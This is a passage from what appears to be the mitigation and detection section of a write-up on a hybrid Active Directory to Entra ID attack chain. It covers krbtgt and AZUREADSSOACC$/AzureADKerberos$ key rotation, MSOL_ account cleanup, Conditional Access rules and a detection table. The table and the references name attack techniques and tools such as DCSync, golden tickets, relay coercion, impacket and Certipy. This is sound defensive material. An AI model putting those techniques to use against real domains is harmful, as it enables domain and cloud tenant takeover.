Reset-KrbtgtKeyInteractive

# Wait ≥10 hours for all legitimate tickets to expire
# Second rotation — removes previous key from trusted state
Reset-KrbtgtKeyInteractive
```

---

### Breaking Phase 5–6: ADSync Server Access and PHS Exploitation

**Treat ADSync servers as Tier 0 / domain controller equivalents**

An ADSync server with Password Hash Sync enabled holds DPAPI-encrypted
credentials that authenticate directly to Azure AD. It has effectively the
same blast radius as a Domain Controller — any attacker who can run code on
it owns both the on-prem domain and the cloud tenant. The access control
posture should match:

- WinRM (5985/5986) restricted via host firewall to dedicated management hosts
- Authentication to the server requires Tier 0 credentials with JIT provisioning
- Anomalous authentication attempts alert immediately (Event 4624 from unexpected sources)

**Audit and clean up MSOL_ accounts**

A standard AADConnect installation creates one MSOL_ account. Finding multiple
MSOL_ accounts in an NTDS dump indicates either a reinstalled AADConnect
(leaving the old account with its DCSync rights intact) or multiple AADConnect
installations. Stale MSOL_ accounts with `Replicating Directory Changes All`
are unmonitored DCSync-equivalent principals:

```powershell
Get-ADUser -Filter {Name -like "MSOL_*"} `
  -Properties PasswordLastSet, Enabled, Description |
  Select-Object Name, Enabled, PasswordLastSet, Description
```

Disable any account that is not the active connector account. Rotate the
active account's password via the AADConnect wizard to ensure it was not
captured in any prior NTDS dump.

---

### Breaking Phase 7: Cloud Pivot via Seamless SSO

**Rotate the AZUREADSSOACC$ Kerberos decryption key**

The AZUREADSSOACC$ silver ticket attack requires the account's current key.
Microsoft exposes a rollover function in the Entra ID portal:

`Entra ID → Azure AD Connect → Seamless single sign-on → Rollover Kerberos decryption key`

This regenerates the key on-premises and in Azure AD simultaneously. The
account's old NT hash — which may already be in an attacker's possession from
an NTDS dump — becomes invalid for ticket forgery immediately.

**Rotate the AzureADKerberos$ key**

`AzureADKerberos$` is a separate account from `AZUREADSSOACC$` and requires a
different rotation procedure. It underpins the Cloud Kerberos Trust feature
used for Passwordless authentication and Windows Hello for Business. Its
NT hash being in the NTDS dump means AES keys for Entra ID Kerberos ticket
forgery are potentially available to an attacker with on-premises DA.

Rotation requires the `AzureADHybridAuthenticationManagement` PowerShell
module (installed with AADConnect 1.6+ or available separately):

```powershell
# Install the module if not present
Install-Module AzureADHybridAuthenticationManagement

# Rotate the AzureADKerberos$ key on-premises and in Entra ID simultaneously
# Both domain credentials and cloud credentials are required
$DomainCred = Get-Credential   # On-prem domain admin
$CloudCred  = Get-Credential   # Entra ID Global Admin

Set-AzureADKerberosServer `
  -Domain corp.local `
  -DomainCredential $DomainCred `
  -CloudCredential $CloudCred

# Verify the rotation succeeded — check the new key generation ID
Get-AzureADKerberosServer `
  -Domain corp.local `
  -DomainCredential $DomainCred `
  -CloudCredential $CloudCred |
  Select-Object Id, KeyVersion, KeyUpdatedOn
```

> The `Id` and `KeyVersion` fields increment after a successful rotation.
> The old NT hash — previously in the attacker's NTDS dump — no longer signs
> valid Entra ID Kerberos tickets after the rotation completes.

**Use cloud-only accounts for privileged cloud roles**

Synchronized accounts inherit the blast radius of on-premises compromise.
Global Administrator and other privileged Entra ID roles assigned to
cloud-synced accounts are reachable via on-premises DA → AZUREADSSOACC$ silver
ticket, MSOL DPAPI extraction, or AzureADKerberos$ forgery. Privileged cloud
roles scoped to cloud-only accounts (never synced from AD) break this
inheritance entirely — an attacker with on-premises DA has no path to impersonate
an identity that never existed in on-premises AD.

**Apply Conditional Access to MSOL_ sync accounts**

MSOL_ accounts authenticate from the ADSync server's IP during normal sync
operations. Locking them down via Conditional Access adds a detection and
blocking layer against credential use from unexpected sources:

```
Entra ID → Security → Conditional Access → New Policy

Name: Block MSOL Sync Accounts from Unexpected Locations
Users: Select the MSOL_* service accounts
Conditions → Locations → Exclude the ADSync server's IP range(s)
Grant: Block access

---

Additional policy:
Name: Block MSOL Interactive Sign-in
Users: Select the MSOL_* service accounts
Conditions → Client apps → Include "Browser" and "Mobile apps and desktop clients"
Grant: Block access
```

The combined effect: MSOL_ account credentials used from any host other than
the ADSync server(s) are blocked at the Entra ID layer. This doesn't prevent
an attacker who already has code execution on the ADSync server, but it blocks
the hash-spray-from-Kali scenario and generates high-fidelity alerts when
the credentials are used from unexpected IPs.

---

### Monitoring: Detecting the Chain

None of the above mitigations are relevant without visibility. The events that
surface this attack chain, in order of phase:

| Phase | What to monitor | Event / Source |
|-------|-----------------|----------------|
| AD enumeration (BloodHound-pattern) | Mass LDAP queries against DC from non-DC/non-admin host — high object-count LDAP operations in short window | Windows LDAP Operational log Event 2887/2889, MDI "LDAP reconnaissance" alert |
| Password spray | High-frequency Event 4625 (failed logon) or 4771 (Kerberos pre-auth failure) from a single source against multiple accounts | Windows Security Event 4625 / 4771, MDI "Password spray" alert |
| Coercion (MS-EFSR) | MS-EFSRPC calls from non-DC hosts to DCs | Windows Security Event 5145 |
| Coercion (MS-RPRN / PrinterBug) | Incoming printer change notification requests to DC from non-print-infrastructure hosts | Security Event 5145 (`\pipe\spoolss`), MDI "Suspicious Spooler service request" |
| ESC8 relay | HTTP auth to `/certsrv/certfnsh.asp` from unexpected source IP | IIS logs (CA server) |
| ESC8 relay | Machine account cert issued from unexpected requestor | ADCS audit Event 4886 |
| PKINIT certificate authentication | TGT request using certificate pre-authentication (PA-PKInit-Client) for a machine account from an unexpected source IP | Windows Security Event 4768 with `Certificate Information` fields populated; source IP should match the DC's own IP for legitimate PKINIT |
| DCSync | DRSUAPI replication from non-DC source | Windows Security Event 4662 (GUID `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2`) |
| Golden ticket creation | **Not detectable** — `impacket-ticketer` is a fully offline operation. No network contact is made during ticket forging. Detection relies on downstream ticket use. | — |
| Golden ticket in use | TGT with anomalous lifetime (>10h) or injected SIDs inconsistent with account's actual group membership | Microsoft Defender for Identity: "Forged PAC" and "Stolen credentials used" alerts |
| WMI execution (impacket-wmiexec) | Incoming WMI connections from unexpected source; `WMI-Activity/Operational` logging of remote WMI operations | WMI-Activity/Operational Event 5861, Security Event 4624 Logon Type 3 from unexpected source |
| ADSync server access — WinRM | WinRM session to ADSync server from non-management source | WinRM Event 91, Windows Security Event 4624 |
| ADSync server access — SQL LocalDB | PowerShell connecting to SQL LocalDB named pipe (`\.\\SharedADSync`) in context of a DA account that is not the ADSync service | PowerShell Script Block Log Event 4104 (`SqlClient.SqlConnection` to LocalDB path), SQL Server audit if enabled |
| ADSync module load | ADSync PowerShell module imported in unexpected user context | PowerShell Script Block Log Event 4104 (`Import-Module ADSync`) |
| MSOL_ account DCSync outside sync window | MSOL_ account performing DRSUAPI replication at unexpected times or from unexpected source | Event 4662 filtered for the MSOL_ account SID; alert on replication requests outside the configured sync interval |
| Seamless SSO abuse | SSO authentication from non-domain-joined host or unexpected IP | Entra ID sign-in logs |
| Cloud credential validation | AADSTS50079 / MFA challenge from unexpected source IP | Entra ID sign-in logs + Identity Protection |

---

## References

| Resource | URL / Citation | Relevance |
|----------|---------------|-----------|
| Will Schroeder & Lee Christensen, "Certified Pre-Owned" | https://specterops.io/assets/resources/Certified_Pre-Owned.pdf | Foundational ADCS ESC1–ESC8 research. ESC8 is documented in Section 4.8. |
| SpecterOps BloodHound — ForceChangePassword edge | https://support.bloodhoundenterprise.io/hc/en-us/articles/17312347318043 | ForceChangePassword ACE definition and abuse mechanics |
| Dirk-jan Mollema, "Impersonating O365 Users With Mimikatz" | https://dirkjanm.io/abusing-azure-ad-sso-with-the-on-prem-account/ | AZUREADSSOACC$ silver ticket technique — original research |
| Dirk-jan Mollema, "Obtaining Domain Admin from Azure AD" | https://dirkjanm.io/obtaining-domain-admin-from-azure-ad-via-cloud-kerberos-trust/ | On-prem to Azure AD attack paths via hybrid trust |
| AADInternals documentation | https://aadinternals.com/ | MSOL DPAPI extraction, cloud path tooling, PHS attack tooling |
| Microsoft KB5005413 — ADCS NTLM relay mitigation | https://support.microsoft.com/kb/5005413 | Official Microsoft guidance for ESC8 / web enrollment relay mitigation. Contains the specific opt-in registry key required for EfsRpc hardening. |
| **Microsoft KB5020805 — Kerberos PAC validation** | https://support.microsoft.com/kb/5020805 | **The specific patch that addresses golden ticket PAC forgery via PAC signature validation. Shipped November 2022, enforcement mode default from October 2023.** |
| **Alex Weinert (Microsoft), "Protecting Microsoft 365 from on-premises attacks"** | https://techcommunity.microsoft.com/t5/microsoft-entra-blog/protecting-microsoft-365-from-on-premises-attacks/ba-p/1751754 | **Authoritative Microsoft guidance on exactly the Phase 5–7 hybrid identity attack chain. Covers isolating cloud admin identities, Conditional Access for sync accounts, and breaking on-prem to cloud trust.** |
| **CISA Advisory AA22-335A — Protecting Against Active Directory Attacks** | https://www.cisa.gov/news-events/cybersecurity-advisories/aa22-335a | **CISA-level guidance on AD attack paths including golden tickets, DCSync, and hybrid identity abuse. Joint advisory with NSA.** |
| Microsoft krbtgt key reset scripts | https://docs.microsoft.com/en-us/windows-server/identity/ad-ds/manage/ad-forest-recovery-resetting-the-krbtgt-password | Official krbtgt rotation procedure |
| Microsoft Entra — Seamless SSO rollover | https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/how-to-connect-sso-faq | AZUREADSSOACC$ key rotation procedure |
| **Microsoft — AzureADKerberos server deployment and rotation** | https://learn.microsoft.com/en-us/entra/identity/authentication/howto-authentication-passwordless-security-key-on-premises | AzureADKerberos$ account management, rotation procedure using AzureADHybridAuthenticationManagement module |
| **Microsoft — Enterprise Access Model (Privileged Access)** | https://learn.microsoft.com/en-us/security/privileged-access-workstations/privileged-access-access-model | Authoritative framework for Tier 0 isolation of ADSync servers, PAW model, and privileged access workstations |
| **Microsoft — Best Practices for Securing Active Directory** | https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/best-practices-for-securing-active-directory | ACL hardening, Tier 0 isolation, ESAE reference model, and ForceChangePassword ACE audit guidance |
| impacket documentation | https://github.com/fortra/impacket | ntlmrelayx, secretsdump, ticketer usage |
| certipy documentation | https://github.com/ly4k/Certipy | ADCS enumeration and exploitation tooling |
| **p0dalirius/Coercer** | https://github.com/p0dalirius/Coercer | The coercion tool used in this chain (v2.4.3). Documents all ~20 coercion primitives, their MS-RPC interface targets, and which are addressed by KB5005413 vs which require service disabling. |
